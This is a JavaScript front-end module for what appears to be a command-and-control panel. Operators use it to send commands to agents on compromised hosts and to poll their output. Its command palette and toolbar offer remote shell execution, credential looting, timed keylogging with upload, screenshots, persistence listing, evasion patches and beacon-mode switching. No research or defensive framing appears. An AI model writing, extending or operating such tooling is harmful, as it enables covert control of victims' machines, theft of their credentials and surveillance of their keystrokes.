window.Terminal = {
    activeSessionId: null,
    _shownReqs: new Set(),   // request_ids already rendered (live history)
    _histTimer: null,

    // Built-in command palette for the hint row. [prefix, description].
    COMMANDS: [
        ['shell ', 'run an OS command (e.g. shell whoami)'],
        ['loot:creds', 'collect all credentials into loot'],
        ['keylog:timed ', 'keylog for N minutes (default 10), then upload to loot'],
        ['keylog:dump', 'dump the accumulated keylog now'],
        ['screenshot', 'capture a screenshot'],
        ['jobs:list', 'list background jobs'],
        ['persist:list', 'list persistence mechanisms'],
        ['evasion:patch_all', 'apply all evasion patches'],
        ['beacon:mode passive', 'switch to beacon (passive) mode'],
        ['beacon:mode active', 'switch to active mode'],
        ['shell:pty_list', 'list interactive PTYs on the host'],
        ['config:sleep ', 'set the sleep interval (ms)'],
        ['config:status', 'show current agent config'],
    ],

    open(id, hostname) {
        this.activeSessionId = id;

        document.getElementById('term-title').textContent = `Session #${id} - ${hostname}`;
        document.getElementById('terminal-modal').classList.remove('hidden');

        const container = document.getElementById('term-output');
        container.innerHTML = '';
        this._shownReqs = new Set();

        this.log('Secure connection established.', 'text-gray-500');
        this.log('Loading history...', 'text-gray-600 italic');

        // Live history: poll so output from OTHER operators on this session
        // appears without anyone refreshing the page.
        if (this._histTimer) clearInterval(this._histTimer);
        this._histTimer = setInterval(() => this._pollHistory(), 3000);
        this._bindHints();

        setTimeout(() => {
            const input = document.getElementById('term-input');
            if (input) input.focus();
        }, 50);

        this.loadHistory(id);
    },

    async loadHistory(id) {
        try {
            const cleanUrl = window.Auth.url.replace(/\/$/, '');
            const res = await fetch(`${cleanUrl}/api/hosts/${id}/history`, {
                headers: { 'X-API-KEY': window.Auth.key }
            });

            if (!res.ok) throw new Error(`History request failed (HTTP ${res.status})`);

            const logs = await res.json();

            const container = document.getElementById('term-output');
            container.innerHTML = '';
            this.log('Secure connection established.', 'text-gray-500');

            if (logs.length === 0) {
                this.log('No previous history.', 'text-gray-600 italic text-xs');
            }

            logs.forEach(entry => this._renderEntry(entry));

            container.scrollTop = container.scrollHeight;

        } catch (e) {
            this.log(`[-] Error loading history: ${e.message}`, 'text-red-500');
        }
    },

    close() {
        this.activeSessionId = null;
        if (this._histTimer) { clearInterval(this._histTimer); this._histTimer = null; }
        this._hideHints();
        document.getElementById('terminal-modal').classList.add('hidden');
    },

    // Render one history entry (used by the initial load and the live
    // poll). Skips entries already shown.
    _renderEntry(entry) {
        if (entry.request_id !== undefined && entry.request_id !== null) {
            if (this._shownReqs.has(entry.request_id)) return;
            this._shownReqs.add(entry.request_id);
        }
        const time = new Date(entry.timestamp).toLocaleTimeString();
        this.log(`[${time}] Output (Req #${entry.request_id}):`, 'text-blue-400 font-bold text-xs mt-2');
        if (entry.command) this.log(`$ ${entry.command}`, 'text-gray-500 font-mono text-xs');
        if (entry.output)  this.log(entry.output, 'text-green-300 font-mono whitespace-pre-wrap');
        if (entry.error)   this.log(`STDERR: ${entry.error}`, 'text-red-400 font-mono whitespace-pre-wrap');
    },

    // Live history poll: fetch and append only entries newer than what we
    // have already rendered.
    async _pollHistory() {
        const id = this.activeSessionId;
        if (!id) return;
        try {
            const cleanUrl = window.Auth.url.replace(/\/$/, '');
            const res = await fetch(`${cleanUrl}/api/hosts/${id}/history`, {
                headers: { 'X-API-KEY': window.Auth.key }
            });
            if (!res.ok) return;
            const logs = await res.json();
            let added = false;
            logs.forEach(entry => {
                if (entry.request_id === undefined || this._shownReqs.has(entry.request_id)) return;
                this._renderEntry(entry);
                added = true;
            });
            if (added) {
                const container = document.getElementById('term-output');
                if (container) container.scrollTop = container.scrollHeight;
            }
        } catch (_e) { /* transient; next poll retries */ }
    },

    // ── Typing hints ─────────────────────────────────────────────────

    _bindHints() {
        const input = document.getElementById('term-input');
        if (!input || input.dataset.hintsBound) return;
        input.dataset.hintsBound = '1';
        input.addEventListener('input', () => this._updateHints());
        input.addEventListener('keydown', e => this._hintKeys(e));
        input.addEventListener('blur', () => setTimeout(() => this._hideHints(), 150));
    },

    _hintMatches() {
        const input = document.getElementById('term-input');
        const v = (input?.value || '').trimStart();
        if (!v) return [];
        return this.COMMANDS.filter(([cmd]) => cmd.toLowerCase().startsWith(v.toLowerCase()));
    },

    _updateHints() {
        const box = document.getElementById('term-hints');
        if (!box) return;
        const matches = this._hintMatches();
        if (!matches.length) { box.style.display = 'none'; return; }
        box.style.display = 'block';
        box.innerHTML = matches.slice(0, 6).map(([cmd, desc]) =>
            `<div class="term-hint-item" data-cmd="${cmd.replace(/"/g, '&quot;')}" ` +
            `style="padding:3px 10px;cursor:pointer;font-size:12px;" ` +
            `onmousedown="event.preventDefault();window.Terminal.applyHint('${cmd.replace(/'/g, "\\'")}')">` +
            `<span style="color:#58a6ff;font-family:monospace;">${cmd}</span>` +
            `<span style="color:#8b949e;margin-left:10px;">${desc}</span></div>`
        ).join('');
    },

    applyHint(cmd) {
        const input = document.getElementById('term-input');
        if (!input) return;
        input.value = cmd;
        input.focus();
        this._updateHints();
    },

    _hintKeys(e) {
        if (e.key === 'Tab') {
            const matches = this._hintMatches();
            if (matches.length) {
                e.preventDefault();
                // One match: complete it. Many: complete the common prefix.
                if (matches.length === 1) this.applyHint(matches[0][0]);
                else {
                    let prefix = matches[0][0];
                    for (const [cmd] of matches) {
                        while (!cmd.toLowerCase().startsWith(prefix.toLowerCase())) {
                            prefix = prefix.slice(0, -1);
                        }
                    }
                    const input = document.getElementById('term-input');
                    input.value = prefix;
                    this._updateHints();
                }
            }
        } else if (e.key === 'Escape') {
            this._hideHints();
        }
    },

    _hideHints() {
        const box = document.getElementById('term-hints');
        if (box) box.style.display = 'none';
    },

    // ── Toolbar actions ──────────────────────────────────────────────

    startKeylog() {
        const minEl = document.getElementById('term-keylog-min');
        const mins = Math.max(1, Math.min(1440, parseInt(minEl?.value, 10) || 10));
        this.sendCommand(`keylog:timed ${mins}`);
    },

    lootCreds() {
        this.sendCommand('loot:creds');
    },

    log(text, classes = '') {
        const div = document.createElement('div');
        div.className = classes;
        div.textContent = text;
        const container = document.getElementById('term-output');
        if (container) {
            container.appendChild(div);
            container.scrollTop = container.scrollHeight;
        }
    },

    async sendCommand(cmd) {
        if (!cmd) return;
        const id = this.activeSessionId;

        // Echo command immediately so the user sees it before the network round-trip.
        this.log(`$ ${cmd}`, 'text-white font-bold font-mono mt-2');

        // The server-side send_command endpoint blocks for up to 30 seconds
        // waiting for the agent to acknowledge the command via a oneshot channel.
        // If the agent is in beacon mode with a long sleep, this produces a 30-second
        // silent wait followed by a 504 timeout. Show a status line immediately so
        // the user knows the command is in-flight.
        const statusDiv = document.createElement('div');
        statusDiv.className = 'text-yellow-600 italic text-xs';
        statusDiv.textContent = '⟳ Sending… (waiting for agent acknowledgment)';
        const container = document.getElementById('term-output');
        if (container) {
            container.appendChild(statusDiv);
            container.scrollTop = container.scrollHeight;
        }

        try {
            const cleanUrl = window.Auth.url.replace(/\/$/, '');
            const res = await fetch(`${cleanUrl}/api/hosts/${id}/command`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json', 'X-API-KEY': window.Auth.key },
                body: JSON.stringify({ command: cmd })
            });

            // Remove the "Sending…" indicator however the request ended.
            statusDiv.remove();

            let data;
            try {
                data = await res.json();
            } catch (_) {
                // Non-JSON response (e.g. a proxy or gateway returning HTML on error).
                this.log(`[-] Server returned non-JSON (HTTP ${res.status})`, 'text-red-500');
                return;
            }

            if (res.status === 504 || data?.error?.includes('timed out')) {
                // The 30-second callback timeout fires when the agent hasn't
                // checked in within that window. This is normal for beacon-mode agents
                // with long sleep intervals. Give actionable guidance instead of a raw
                // JSON error blob.
                this.log(
                    '[-] Agent did not acknowledge in 30 s. It is likely in beacon mode (long sleep). ' +
                    'Activate fast mode from the Sessions page and try again.',
                    'text-yellow-400'
                );
                return;
            }

            if (!res.ok || data.status !== 'queued') {
                const msg = data?.error || JSON.stringify(data);
                this.log(`[-] Error: ${msg}`, 'text-red-500');
                return;
            }

            this.log(
                `[+] Queued (Req #${data.request_id}) - waiting for output…`,
                'text-gray-500 italic text-xs'
            );
            this.pollOutput(id, data.request_id);
            if (window.UI) window.UI.addLog(`Sent "${cmd}" to Session #${id}`);
            // Update evasion badges immediately for evasion commands so the
            // host-table badge row reflects the new state without waiting for
            // a full history re-fetch.
            window.EvasionFlags?.onCommand(id, cmd);

        } catch (e) {
            statusDiv.remove();
            this.log(`[-] Network error: ${e.message}`, 'text-red-500');
        }
    },

    pollOutput(sessId, reqId) {
        let attempts = 0;
        const cleanUrl = window.Auth.url.replace(/\/$/, '');
        const MAX_ATTEMPTS = 60; // 60 × 1 s = 60 s max wait

        const poller = setInterval(async () => {
            attempts++;

            if (attempts > MAX_ATTEMPTS) {
                clearInterval(poller);
                this.log('[-] Timed out waiting for output.', 'text-red-500');
                return;
            }

            try {
                const res = await fetch(`${cleanUrl}/api/hosts/${sessId}/output/${reqId}`, {
                    headers: { 'X-API-KEY': window.Auth.key }
                });

                if (res.status === 200) {
                    const data = await res.json();
                    clearInterval(poller);

                    // Only show the exit-code line when it is non-zero.
                    // A command that succeeds silently (no stdout, no stderr,
                    // exit_code 0) would previously show nothing at all - the
                    // user had no idea the command completed. Confirm completion.
                    if (data.output) {
                        this.log(data.output, 'text-green-300 font-mono whitespace-pre-wrap');
                    }
                    if (data.error) {
                        this.log(`STDERR: ${data.error}`, 'text-red-400 font-mono');
                    }
                    if (!data.output && !data.error) {
                        this.log('(no output)', 'text-gray-600 italic text-xs');
                    }
                    if (data.exit_code !== 0) {
                        this.log(`[Exit: ${data.exit_code}]`, 'text-gray-500 text-xs');
                    }
                    return;
                }

                // 404 means "not ready yet" - keep polling silently.
                if (res.status === 404) return;

                // Any other status (401, 403, 500, …) previously cleared the
                // interval with no message, leaving the terminal in a silent hang.
                // Surface the problem now so the user knows what happened.
                if (res.status === 401 || res.status === 403) {
                    clearInterval(poller);
                    this.log('[-] Auth error while polling for output. Try logging in again.', 'text-red-500');
                    return;
                }

                clearInterval(poller);
                this.log(`[-] Unexpected status ${res.status} while polling for output.`, 'text-red-500');

            } catch (e) {
                // Previously `clearInterval(poller)` with no message - silent failure.
                // Now we log the error so the user knows polling stopped.
                clearInterval(poller);
                this.log(`[-] Network error while polling: ${e.message}`, 'text-red-500');
            }
        }, 1000);
    }
};